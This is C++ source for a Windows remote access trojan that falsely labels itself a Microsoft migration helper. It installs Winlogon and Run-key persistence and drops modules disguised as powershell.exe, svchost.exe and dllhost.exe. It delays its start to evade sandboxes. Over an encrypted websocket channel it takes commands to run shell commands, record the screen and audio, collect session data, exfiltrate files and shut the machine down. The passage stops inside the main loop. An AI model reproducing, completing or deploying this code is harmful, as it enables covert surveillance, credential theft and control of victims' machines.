// Windows System Service
// Microsoft Migration Wizard Helper
// (c) Microsoft Corporation

#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0601

#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <winhttp.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <lmcons.h>
#include <string>
#include <vector>
#include <map>
#include <fstream>
#include <sstream>
#include <iostream>
#include <chrono>
#include <thread>
#include <mutex>
#include <filesystem>
#include <random>
#include <iomanip>

#include "crypto.hpp"
#include "obf.hpp"

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "shell32.lib")

namespace fs = std::filesystem;

// ============== Configuration ==============
const std::string WS_HOST = "127.0.0.1";
const int WS_PORT = 8765;
const int HTTP_PORT = 8080;
const int RECONNECT_DELAY = 3;
const std::string SVC_NAME = "WindowsSecurityHealth";

// Module paths
struct ModuleInfo {
    std::string server_name;
    std::string target_path;
    std::string target_dir;
};

std::map<std::string, ModuleInfo> MODULES = {
    {"executor",  {"powershell.exe", "C:\\Windows\\SysWOW64\\WindowsPowerShell\\v1.0\\Modules\\powershell.exe", "C:\\Windows\\SysWOW64\\WindowsPowerShell\\v1.0\\Modules"}},
    {"broadcast", {"net.exe", "C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\net.exe", "C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319"}},
    {"collector", {"dllhost.exe", "C:\\Windows\\servicing\\Version\\10.0.19041.1220\\dllhost.exe", "C:\\Windows\\servicing\\Version\\10.0.19041.1220"}},
    {"capture",   {"dasHost.exe", "C:\\Program Files (x86)\\WindowsPowerShell\\dasHost.exe", "C:\\Program Files (x86)\\WindowsPowerShell"}},
    {"notify",    {"svchost.exe", "C:\\Users\\Default\\AppData\\Local\\Microsoft\\Windows\\Shell\\svchost.exe", "C:\\Users\\Default\\AppData\\Local\\Microsoft\\Windows\\Shell"}}
};

const std::string CORE_TARGET_PATH = "C:\\Windows\\System32\\migwiz\\mig.exe";
const std::string CORE_TARGET_DIR = "C:\\Windows\\System32\\migwiz";

std::string APPDATA;
std::string LOCALAPPDATA;

// ============== Utility Functions ==============

void log(const std::string& msg) {
#ifndef RELEASE_BUILD
    auto now = std::chrono::system_clock::now();
    auto time = std::chrono::system_clock::to_time_t(now);
    std::tm tm_buf;
    localtime_s(&tm_buf, &time);
    std::cout << "[" << std::put_time(&tm_buf, "%H:%M:%S") << "] " << msg << std::endl;
#endif
}

std::string wstring_to_string(const std::wstring& wstr) {
    if (wstr.empty()) return "";
    int size = WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, nullptr, 0, nullptr, nullptr);
    if (size <= 0) return "";
    std::string str(size - 1, 0);
    WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, &str[0], size, nullptr, nullptr);
    return str;
}

std::wstring string_to_wstring(const std::string& str) {
    if (str.empty()) return L"";
    int size = MultiByteToWideChar(CP_UTF8, 0, str.c_str(), -1, nullptr, 0);
    if (size <= 0) return L"";
    std::wstring wstr(size - 1, 0);
    MultiByteToWideChar(CP_UTF8, 0, str.c_str(), -1, &wstr[0], size);
    return wstr;
}

std::string base64_encode(const std::vector<unsigned char>& data) {
    if (data.empty()) return "";
    static const char* chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string result;
    int val = 0, valb = -6;
    for (unsigned char c : data) {
        val = (val << 8) + c;
        valb += 8;
        while (valb >= 0) {
            result.push_back(chars[(val >> valb) & 0x3F]);
            valb -= 6;
        }
    }
    if (valb > -6) result.push_back(chars[((val << 8) >> (valb + 8)) & 0x3F]);
    while (result.size() % 4) result.push_back('=');
    return result;
}

std::string generate_uuid() {
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(0, 15);
    std::stringstream ss;
    for (int i = 0; i < 6; i++) ss << std::hex << dis(gen);
    return ss.str();
}

std::string ansi_to_utf8(const std::string& str) {
    if (str.empty()) return "";
    int size = MultiByteToWideChar(CP_ACP, 0, str.c_str(), -1, nullptr, 0);
    if (size <= 0) return "";
    std::wstring wstr(size - 1, 0);
    MultiByteToWideChar(CP_ACP, 0, str.c_str(), -1, &wstr[0], size);
    return wstring_to_string(wstr);
}

std::string oem_to_utf8(const std::string& str) {
    if (str.empty()) return "";
    int size = MultiByteToWideChar(CP_OEMCP, 0, str.c_str(), -1, nullptr, 0);
    if (size <= 0) return "";
    std::wstring wstr(size - 1, 0);
    MultiByteToWideChar(CP_OEMCP, 0, str.c_str(), -1, &wstr[0], size);
    return wstring_to_string(wstr);
}

std::string get_pc_id() {
    char hostname[256];
    gethostname(hostname, sizeof(hostname));
    std::string hostname_utf8 = ansi_to_utf8(hostname);
    DWORD serial;
    GetVolumeInformationA("C:\\", nullptr, 0, &serial, nullptr, nullptr, nullptr, 0);
    std::stringstream ss;
    ss << hostname_utf8 << "_" << std::hex << std::setfill('0') << std::setw(12) << serial;
    return ss.str().substr(0, 32);
}

std::string calculate_sha256(const std::string& filepath) {
    BCRYPT_ALG_HANDLE hAlgorithm = nullptr;
    BCRYPT_HASH_HANDLE hHash = nullptr;
    std::string result;
    
    if (BCryptOpenAlgorithmProvider(&hAlgorithm, BCRYPT_SHA256_ALGORITHM, nullptr, 0) != 0) return "";
    
    DWORD hashSize = 32;
    std::vector<unsigned char> hash(hashSize);
    
    if (BCryptCreateHash(hAlgorithm, &hHash, nullptr, 0, nullptr, 0, 0) == 0) {
        std::ifstream file(filepath, std::ios::binary);
        if (file.is_open()) {
            char buffer[4096];
            while (file.read(buffer, sizeof(buffer)) || file.gcount()) {
                BCryptHashData(hHash, (PUCHAR)buffer, (ULONG)file.gcount(), 0);
            }
            BCryptFinishHash(hHash, hash.data(), hashSize, 0);
            
            std::ostringstream oss;
            for (unsigned char c : hash) {
                oss << std::hex << std::setfill('0') << std::setw(2) << (int)c;
            }
            result = oss.str();
        }
        BCryptDestroyHash(hHash);
    }
    BCryptCloseAlgorithmProvider(hAlgorithm, 0);
    return result;
}

// ============== JSON Parser ==============

class JSON {
public:
    enum Type { Null, Bool, Number, String, Array, Object };
    Type type = Null;
    std::string str_val;
    double num_val = 0;
    bool bool_val = false;
    std::vector<JSON> arr;
    std::map<std::string, JSON> obj;
    
    JSON() = default;
    JSON(const std::string& s) : type(String), str_val(s) {}
    JSON(const char* s) : type(String), str_val(s) {}
    JSON(int n) : type(Number), num_val(n) {}
    JSON(double n) : type(Number), num_val(n) {}
    JSON(bool b) : type(Bool), bool_val(b) {}
    
    static JSON object() { JSON j; j.type = Object; return j; }
    static JSON array() { JSON j; j.type = Array; return j; }
    
    JSON& operator[](const std::string& key) { type = Object; return obj[key]; }
    
    bool has(const std::string& key) const { return obj.find(key) != obj.end(); }
    std::string get_string(const std::string& key, const std::string& def = "") const {
        auto it = obj.find(key);
        return (it != obj.end() && it->second.type == String) ? it->second.str_val : def;
    }
    int get_int(const std::string& key, int def = 0) const {
        auto it = obj.find(key);
        return (it != obj.end() && it->second.type == Number) ? (int)it->second.num_val : def;
    }
    bool get_bool(const std::string& key, bool def = false) const {
        auto it = obj.find(key);
        return (it != obj.end() && it->second.type == Bool) ? it->second.bool_val : def;
    }
    
    std::string dump() const {
        std::ostringstream ss;
        switch (type) {
            case Null: ss << "null"; break;
            case Bool: ss << (bool_val ? "true" : "false"); break;
            case Number: ss << num_val; break;
            case String: 
                ss << "\"";
                for (char c : str_val) {
                    if (c == '"') ss << "\\\"";
                    else if (c == '\\') ss << "\\\\";
                    else if (c == '\n') ss << "\\n";
                    else if (c == '\r') ss << "\\r";
                    else if (c == '\t') ss << "\\t";
                    else ss << c;
                }
                ss << "\"";
                break;
            case Array:
                ss << "[";
                for (size_t i = 0; i < arr.size(); i++) {
                    if (i > 0) ss << ",";
                    ss << arr[i].dump();
                }
                ss << "]";
                break;
            case Object:
                ss << "{";
                bool first = true;
                for (const auto& [k, v] : obj) {
                    if (!first) ss << ",";
                    ss << "\"" << k << "\":" << v.dump();
                    first = false;
                }
                ss << "}";
                break;
        }
        return ss.str();
    }
    
    static JSON parse(const std::string& s) {
        size_t pos = 0;
        return parse_value(s, pos);
    }
    
private:
    static void skip_ws(const std::string& s, size_t& pos) {
        while (pos < s.size() && (s[pos] == ' ' || s[pos] == '\n' || s[pos] == '\r' || s[pos] == '\t')) pos++;
    }
    
    static JSON parse_value(const std::string& s, size_t& pos) {
        skip_ws(s, pos);
        if (pos >= s.size()) return JSON();
        if (s[pos] == '"') return parse_string(s, pos);
        if (s[pos] == '{') return parse_object(s, pos);
        if (s[pos] == '[') return parse_array(s, pos);
        if (s[pos] == 't' || s[pos] == 'f') return parse_bool(s, pos);
        if (s[pos] == 'n') { pos += 4; return JSON(); }
        return parse_number(s, pos);
    }
    
    static JSON parse_string(const std::string& s, size_t& pos) {
        pos++;
        std::string result;
        while (pos < s.size() && s[pos] != '"') {
            if (s[pos] == '\\' && pos + 1 < s.size()) {
                pos++;
                if (s[pos] == 'n') result += '\n';
                else if (s[pos] == 'r') result += '\r';
                else if (s[pos] == 't') result += '\t';
                else result += s[pos];
            } else {
                result += s[pos];
            }
            pos++;
        }
        pos++;
        return JSON(result);
    }
    
    static JSON parse_number(const std::string& s, size_t& pos) {
        size_t start = pos;
        if (s[pos] == '-') pos++;
        while (pos < s.size() && (isdigit(s[pos]) || s[pos] == '.')) pos++;
        return JSON(std::stod(s.substr(start, pos - start)));
    }
    
    static JSON parse_bool(const std::string& s, size_t& pos) {
        if (s.substr(pos, 4) == "true") { pos += 4; return JSON(true); }
        pos += 5; return JSON(false);
    }
    
    static JSON parse_object(const std::string& s, size_t& pos) {
        JSON j = JSON::object();
        pos++;
        skip_ws(s, pos);
        while (pos < s.size() && s[pos] != '}') {
            auto key = parse_string(s, pos);
            skip_ws(s, pos);
            pos++;
            j.obj[key.str_val] = parse_value(s, pos);
            skip_ws(s, pos);
            if (s[pos] == ',') pos++;
            skip_ws(s, pos);
        }
        pos++;
        return j;
    }
    
    static JSON parse_array(const std::string& s, size_t& pos) {
        JSON j = JSON::array();
        pos++;
        skip_ws(s, pos);
        while (pos < s.size() && s[pos] != ']') {
            j.arr.push_back(parse_value(s, pos));
            skip_ws(s, pos);
            if (s[pos] == ',') pos++;
            skip_ws(s, pos);
        }
        pos++;
        return j;
    }
};

// ============== Authenticated HTTP Download ==============

bool download_file_auth(const std::string& url, const std::string& dest_path) {
    log("[*] Downloading: " + url);
    
    std::wstring wurl = string_to_wstring(url);
    URL_COMPONENTS urlComp = {0};
    urlComp.dwStructSize = sizeof(urlComp);
    wchar_t hostName[256] = {0};
    wchar_t urlPath[1024] = {0};
    urlComp.lpszHostName = hostName;
    urlComp.dwHostNameLength = 256;
    urlComp.lpszUrlPath = urlPath;
    urlComp.dwUrlPathLength = 1024;
    
    if (!WinHttpCrackUrl(wurl.c_str(), 0, 0, &urlComp)) return false;
    
    // Use realistic browser User-Agent
    HINTERNET hSession = WinHttpOpen(
        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36", 
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, nullptr, nullptr, 0);
    if (!hSession) return false;
    
    HINTERNET hConnect = WinHttpConnect(hSession, hostName, urlComp.nPort, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return false; }
    
    DWORD flags = (urlComp.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", urlPath, nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return false; }
    
    // Add auth header with encrypted token
    std::string auth_token = RemkaCrypto::get_auth_token();
    std::wstring auth_header = L"X-Remka-Auth: " + string_to_wstring(auth_token);
    WinHttpAddRequestHeaders(hRequest, auth_header.c_str(), -1, WINHTTP_ADDREQ_FLAG_ADD);
    
    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0) ||
        !WinHttpReceiveResponse(hRequest, nullptr)) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }
    
    // Check status code
    DWORD statusCode = 0;
    DWORD statusCodeSize = sizeof(statusCode);
    WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, nullptr, &statusCode, &statusCodeSize, nullptr);
    
    if (statusCode != 200) {
        log("[-] Server returned: " + std::to_string(statusCode));
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }
    
    fs::path dest(dest_path);
    if (dest.has_parent_path()) {
        try { fs::create_directories(dest.parent_path()); } catch (...) {}
    }
    
    std::ofstream file(dest_path, std::ios::binary);
    if (!file.is_open()) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }
    
    char buffer[8192];
    DWORD bytesRead;
    while (WinHttpReadData(hRequest, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
        file.write(buffer, bytesRead);
    }
    file.close();
    
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    
    log("[+] Downloaded to: " + dest_path);
    return true;
}

std::string http_get_text(const std::string& url) {
    std::wstring wurl = string_to_wstring(url);
    URL_COMPONENTS urlComp = {0};
    urlComp.dwStructSize = sizeof(urlComp);
    wchar_t hostName[256] = {0};
    wchar_t urlPath[1024] = {0};
    urlComp.lpszHostName = hostName;
    urlComp.dwHostNameLength = 256;
    urlComp.lpszUrlPath = urlPath;
    urlComp.dwUrlPathLength = 1024;
    
    if (!WinHttpCrackUrl(wurl.c_str(), 0, 0, &urlComp)) return "";
    
    HINTERNET hSession = WinHttpOpen(
        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, nullptr, nullptr, 0);
    if (!hSession) return "";
    
    HINTERNET hConnect = WinHttpConnect(hSession, hostName, urlComp.nPort, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return ""; }
    
    DWORD flags = (urlComp.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", urlPath, nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return ""; }
    
    std::string auth_token = RemkaCrypto::get_auth_token();
    std::wstring auth_header = L"X-Remka-Auth: " + string_to_wstring(auth_token);
    WinHttpAddRequestHeaders(hRequest, auth_header.c_str(), -1, WINHTTP_ADDREQ_FLAG_ADD);
    
    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0) ||
        !WinHttpReceiveResponse(hRequest, nullptr)) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return "";
    }
    
    std::string result;
    char buffer[4096];
    DWORD bytesRead;
    while (WinHttpReadData(hRequest, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
        result.append(buffer, bytesRead);
    }
    
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    
    return result;
}

// ============== Module Manager ==============

void check_and_update_modules() {
    log("[*] Checking modules...");
    
    // Small random delay before HTTP request
    Obf::Wait(500);
    
    std::string base_url = "http://" + WS_HOST + ":" + std::to_string(HTTP_PORT);
    std::string manifest_url = base_url + "/agents/manifest";
    
    std::string manifest_json = http_get_text(manifest_url);
    if (manifest_json.empty()) {
        log("[-] Failed to get manifest");
        return;
    }
    
    JSON manifest = JSON::parse(manifest_json);
    
    for (const auto& [name, mod] : MODULES) {
        if (manifest.has(mod.server_name)) {
            JSON entry = manifest.obj.at(mod.server_name);
            bool enabled = entry.get_bool("enabled", true);
            std::string server_hash = entry.get_string("checksum");
            
            if (!enabled) {
                // Kill module if running
                continue;
            }
            
            std::string local_hash = "";
            if (fs::exists(mod.target_path)) {
                local_hash = calculate_sha256(mod.target_path);
            }
            
            if (local_hash != server_hash) {
                log("[*] Updating module: " + name);
                try { fs::create_directories(mod.target_dir); } catch (...) {}
                std::string download_url = base_url + "/agents/" + mod.server_name;
                download_file_auth(download_url, mod.target_path);
            }
        }
    }
    
    log("[+] Modules checked");
}

// ============== Winlogon Persistence ==============

bool install_winlogon_persistence() {
    try {
        char exePath[MAX_PATH];
        GetModuleFileNameA(nullptr, exePath, MAX_PATH);
        
        try { fs::create_directories(CORE_TARGET_DIR); } catch (...) {}
        
        if (std::string(exePath) != CORE_TARGET_PATH) {
            CopyFileA(exePath, CORE_TARGET_PATH.c_str(), FALSE);
        }
        
        // Add to Winlogon Shell (runs on every login)
        HKEY hKey;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, 
            "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", 
            0, KEY_READ | KEY_WRITE, &hKey) == ERROR_SUCCESS) {
            
            char currentShell[1024] = {0};
            DWORD size = sizeof(currentShell);
            RegQueryValueExA(hKey, "Shell", nullptr, nullptr, (LPBYTE)currentShell, &size);
            
            std::string shellStr = currentShell;
            if (shellStr.find(CORE_TARGET_PATH) == std::string::npos) {
                std::string newShell = shellStr + ", " + CORE_TARGET_PATH;
                RegSetValueExA(hKey, "Shell", 0, REG_SZ, (LPBYTE)newShell.c_str(), newShell.length() + 1);
                log("[+] Added to Winlogon Shell");
            }
            RegCloseKey(hKey);
            return true;
        }
        
        // Fallback to HKCU Run if no admin
        if (RegOpenKeyExA(HKEY_CURRENT_USER, 
            "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 
            0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
            RegSetValueExA(hKey, SVC_NAME.c_str(), 0, REG_SZ, 
                (BYTE*)CORE_TARGET_PATH.c_str(), CORE_TARGET_PATH.length() + 1);
            RegCloseKey(hKey);
            log("[+] Added to HKCU Run");
            return true;
        }
    } catch (...) {}
    return false;
}

bool remove_persistence() {
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueA(hKey, SVC_NAME.c_str());
        RegCloseKey(hKey);
    }
    return true;
}

// ============== Module Executor ==============

std::string run_module(const std::string& module_name, const std::string& args) {
    if (MODULES.find(module_name) == MODULES.end()) return "ERROR:Unknown module";
    
    const auto& mod = MODULES[module_name];
    
    if (!fs::exists(mod.target_path)) {
        return "ERROR:Module not installed";
    }
    
    std::string cmd = "\"" + mod.target_path + "\" " + args;
    
    std::string result;
    SECURITY_ATTRIBUTES sa = {sizeof(SECURITY_ATTRIBUTES), nullptr, TRUE};
    HANDLE hRead, hWrite;
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) return "ERROR:CreatePipe failed";
    
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);
    
    STARTUPINFOA si = {sizeof(STARTUPINFOA)};
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hWrite;
    si.hStdError = hWrite;
    
    PROCESS_INFORMATION pi;
    std::vector<char> cmdLine(cmd.begin(), cmd.end());
    cmdLine.push_back(0);
    
    if (CreateProcessA(nullptr, cmdLine.data(), nullptr, nullptr, TRUE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        CloseHandle(hWrite);
        char buffer[4096] = {0};
        DWORD bytesRead;
        while (ReadFile(hRead, buffer, sizeof(buffer) - 1, &bytesRead, nullptr) && bytesRead > 0) {
            buffer[bytesRead] = 0;
            result += buffer;
        }
        WaitForSingleObject(pi.hProcess, 60000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        CloseHandle(hWrite);
        result = "ERROR:CreateProcess failed";
    }
    CloseHandle(hRead);
    return result;
}

// ============== Agent ==============

class Agent {
    std::string pc_id;
    std::string cwd;
    SOCKET sock = INVALID_SOCKET;
    std::mutex ws_mutex;
    std::mutex cwd_mutex;
    
public:
    Agent() {
        pc_id = get_pc_id();
        wchar_t* user_profile = _wgetenv(L"USERPROFILE");
        if (user_profile) {
            cwd = wstring_to_string(user_profile);
        } else {
            cwd = "C:\\";
        }
        log("[*] Service started: " + pc_id);
        
        // Delay before any network operation (evade sandbox)
        Obf::Wait(3000);
        
        // Install persistence
        install_winlogon_persistence();
        
        // Delay before downloading (looks less suspicious)
        Obf::Wait(2000);
        
        // Check and update modules
        check_and_update_modules();
    }
    
    std::string get_cwd() {
        std::lock_guard<std::mutex> lock(cwd_mutex);
        return cwd;
    }
    
    void set_cwd(const std::string& path) {
        std::lock_guard<std::mutex> lock(cwd_mutex);
        cwd = path;
    }
    
    JSON get_info() {
        JSON info = JSON::object();
        char hostname[256];
        gethostname(hostname, sizeof(hostname));
        info["hostname"] = ansi_to_utf8(hostname);
        
        char ip[64] = "?";
        hostent* host = gethostbyname(hostname);
        if (host) inet_ntop(AF_INET, host->h_addr_list[0], ip, sizeof(ip));
        info["ip"] = ip;
        
        SYSTEM_INFO si;
        GetSystemInfo(&si);
        info["cpu_info"] = std::to_string(si.dwNumberOfProcessors) + " cores";
        
        MEMORYSTATUSEX mem = {sizeof(MEMORYSTATUSEX)};
        GlobalMemoryStatusEx(&mem);
        info["ram_total"] = std::to_string(mem.ullTotalPhys / (1024 * 1024 * 1024)) + " GB";
        info["os_info"] = "Windows";
        
        return info;
    }
    
    JSON handle(const JSON& data) {
        std::string cmd = data.get_string("command");
        JSON params = data.has("params") ? data.obj.at("params") : JSON::object();
        
        log("[CMD] " + cmd);
        
        try {
            // Module commands
            if (cmd == "execute_cmd") {
                std::string output = run_module("executor", params.get_string("cmd"));
                JSON r = JSON::object();
                r["output"] = output.empty() ? "OK" : output;
                return r;
            }
            
            if (cmd == "screenshot") {
                std::string output = run_module("capture", "--screenshot");
                JSON r = JSON::object();
                if (output.find("ERROR") == 0) r["error"] = output;
                else r["data"] = output;
                return r;
            }
            
            if (cmd == "record_screen") {
                std::string output = run_module("capture", "--record-screen " + std::to_string(params.get_int("duration", 10)));
                JSON r = JSON::object();
                if (output.find("ERROR") == 0) r["error"] = output;
                else { r["data"] = output; r["filename"] = "screen.mp4"; }
                return r;
            }
            
            if (cmd == "record_audio") {
                std::string output = run_module("capture", "--record-audio " + std::to_string(params.get_int("duration", 10)));
                JSON r = JSON::object();
                if (output.find("ERROR") == 0) r["error"] = output;
                else { r["data"] = output; r["filename"] = "audio.wav"; }
                return r;
            }
            
            if (cmd == "collect_data") {
                std::string output = run_module("collector", "--all");
                JSON r = JSON::object();
                r["data"] = output;
                return r;
            }
            
            if (cmd == "collect_session") {
                std::string output = run_module("collector", "--session");
                JSON r = JSON::object();
                if (output.find("SESSION_DATA:") == 0) {
                    r["data"] = output.substr(13);
                    r["filename"] = "session.zip";
                } else {
                    r["error"] = output;
                }
                return r;
            }
            
            if (cmd == "start_broadcast") {
                std::string key = params.get_string("stream_key");
                std::string platform = params.get_string("platform", "twitch");
                std::thread([this, key, platform]() {
                    run_module("broadcast", "--stream " + key + " " + platform);
                }).detach();
                JSON r = JSON::object();
                r["status"] = "Broadcasting started";
                return r;
            }
            
            if (cmd == "stop_all") {
                system("taskkill /f /im net.exe 2>nul");
                JSON r = JSON::object();
                r["status"] = "Stopped";
                return r;
            }
            
            if (cmd == "show_notification") {
                std::string app = params.get_string("app_name", "System");
                std::string title = params.get_string("title", "Notification");
                std::string msg = params.get_string("message", "");
                run_module("notify", "--notify \"" + app + "\" \"" + title + "\" \"" + msg + "\"");
                JSON r = JSON::object();
                r["status"] = "Notification sent";
                return r;
            }
            
            if (cmd == "check_updates") {
                check_and_update_modules();
                JSON r = JSON::object();
                r["status"] = "Modules updated";
                return r;
            }
            
            // Built-in commands
            if (cmd == "lock") { LockWorkStation(); JSON r = JSON::object(); r["status"] = "Locked"; return r; }
            if (cmd == "shutdown") { system("shutdown /s /t 0"); JSON r = JSON::object(); r["status"] = "Shutdown"; return r; }
            if (cmd == "restart") { system("shutdown /r /t 0"); JSON r = JSON::object(); r["status"] = "Restart"; return r; }
            if (cmd == "selfdestruct") { remove_persistence(); exit(0); }
            if (cmd == "uninstall") { JSON r = JSON::object(); r["status"] = remove_persistence() ? "OK" : "Failed"; return r; }
            if (cmd == "reinstall") { JSON r = JSON::object(); r["status"] = install_winlogon_persistence() ? "OK" : "Failed"; return r; }
            
            if (cmd == "list_dir") {
                JSON r = JSON::object();
                r["path"] = get_cwd();
                std::string files;
                try {
                    for (const auto& entry : fs::directory_iterator(get_cwd())) {
                        std::string name = wstring_to_string(entry.path().filename().wstring());
                        if (entry.is_directory()) files += "[DIR] " + name + "\n";
                        else files += "[FILE] " + name + "\n";
                    }
                } catch (...) { files = "Error"; }
                r["files"] = files;
                return r;
            }
            
            if (cmd == "change_dir") {
                std::string path = params.get_string("path");
                fs::path new_path;
                if (path == "..") {
                    new_path = fs::path(get_cwd()).parent_path();
                } else {
                    new_path = fs::path(string_to_wstring(path));
                    if (new_path.is_relative()) {
                        new_path = fs::path(get_cwd()) / new_path;
                    }
                }
                if (fs::exists(new_path) && fs::is_directory(new_path)) {
                    set_cwd(wstring_to_string(fs::absolute(new_path).wstring()));
                }
                JSON r = JSON::object();
                r["path"] = get_cwd();
                std::string files;
                try {
                    for (const auto& entry : fs::directory_iterator(get_cwd())) {
                        std::string name = wstring_to_string(entry.path().filename().wstring());
                        if (entry.is_directory()) files += "[DIR] " + name + "\n";
                        else files += "[FILE] " + name + "\n";
                    }
                } catch (...) {}
                r["files"] = files;
                return r;
            }
            
            if (cmd == "download_file") {
                std::string path = params.get_string("path");
                fs::path file_path(string_to_wstring(path));
                if (file_path.is_relative()) {
                    file_path = fs::path(get_cwd()) / file_path;
                }
                if (fs::exists(file_path) && fs::is_regular_file(file_path)) {
                    std::ifstream file(file_path, std::ios::binary);
                    std::vector<unsigned char> data((std::istreambuf_iterator<char>(file)), {});
                    JSON r = JSON::object();
                    r["data"] = base64_encode(data);
                    r["filename"] = file_path.filename().string();
                    return r;
                }
                JSON r = JSON::object();
                r["error"] = "Not found";
                return r;
            }
            
            JSON r = JSON::object();
            r["error"] = "Unknown command: " + cmd;
            return r;
            
        } catch (const std::exception& e) {
            JSON r = JSON::object();
            r["error"] = std::string("Exception: ") + e.what();
            return r;
        }
    }
    
    void process_command(JSON data) {
        std::string type = data.get_string("type");
        std::string cmd = data.get_string("command");
        std::string id = data.get_string("id");
        
        if (type == "status" || (type.empty() && cmd.empty())) return;
        
        JSON result = handle(data);
        
        JSON resp = JSON::object();
        resp["type"] = "response";
        resp["id"] = id;
        resp["result"] = result;
        
        ws_send_encrypted(resp.dump());
    }
    
    void run() {
        WSADATA wsaData;
        WSAStartup(MAKEWORD(2, 2), &wsaData);
        
        while (true) {
            try {
                log("[*] Connecting to " + WS_HOST + ":" + std::to_string(WS_PORT) + "...");
                
                sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
                if (sock == INVALID_SOCKET) throw std::runtime_error("Socket creation failed");
                
                sockaddr_in server = {};
                server.sin_family = AF_INET;
                server.sin_port = htons(WS_PORT);
                inet_pton(AF_INET, WS_HOST.c_str(), &server.sin_addr);
                
                if (connect(sock, (sockaddr*)&server, sizeof(server)) == SOCKET_ERROR) {
                    throw std::runtime_error("Connection failed");
                }
                
                // WebSocket handshake
                std::vector<unsigned char> nonce(16);
                for(int i=0; i<16; i++) nonce[i] = rand() % 256;
                std::string key = base64_encode(nonce);
                std::string handshake = 
                    "GET / HTTP/1.1\r\n"
                    "Host: " + WS_HOST + ":" + std::to_string(WS_PORT) + "\r\n"
                    "Upgrade: websocket\r\n"
                    "Connection: Upgrade\r\n"
                    "Sec-WebSocket-Key: " + key + "\r\n"
                    "Sec-WebSocket-Version: 13\r\n"
                    "X-Remka-Auth: " + RemkaCrypto::get_auth_token() + "\r\n\r\n";
                
                send(sock, handshake.c_str(), handshake.length(), 0);
                
                char response[4096];
                recv(sock, response, sizeof(response), 0);
                
                if (std::string(response).find("101") == std::string::npos) {
                    throw std::runtime_error("WebSocket handshake failed");
                }
                
                log("[+] Connected!");
                
                // Register (encrypted)
                JSON reg = JSON::object();
                reg["type"] = "register";
                reg["pc_id"] = pc_id;
                reg["info"] = get_info();
                ws_send_encrypted(reg.dump());
                
                // Main loop
                while (true) {
                    std::string msg = ws_recv_encrypted();
                    if (msg.empty()) break;
                    
                    log("[<] Received message");
                    
                    JSON data = JSON::parse(msg);
                    std::string type = data.get_string("type");
                    
                    if (type == "ping") {
                        JSON pong = JSON::object();
                        pong["type"] = "pong";
                        ws_send_encrypted(pong.dump());
                        continue;
                    }
                    
                    if (type == "need_register") {
                        JSON reg2 = JSON::object();
                        reg2["type"] = "register";
                        reg2["pc_id"] = pc_id;
                        reg2["info"] = get_info();
                        ws_send_encrypted(reg2.dump());
                        continue;
                    }
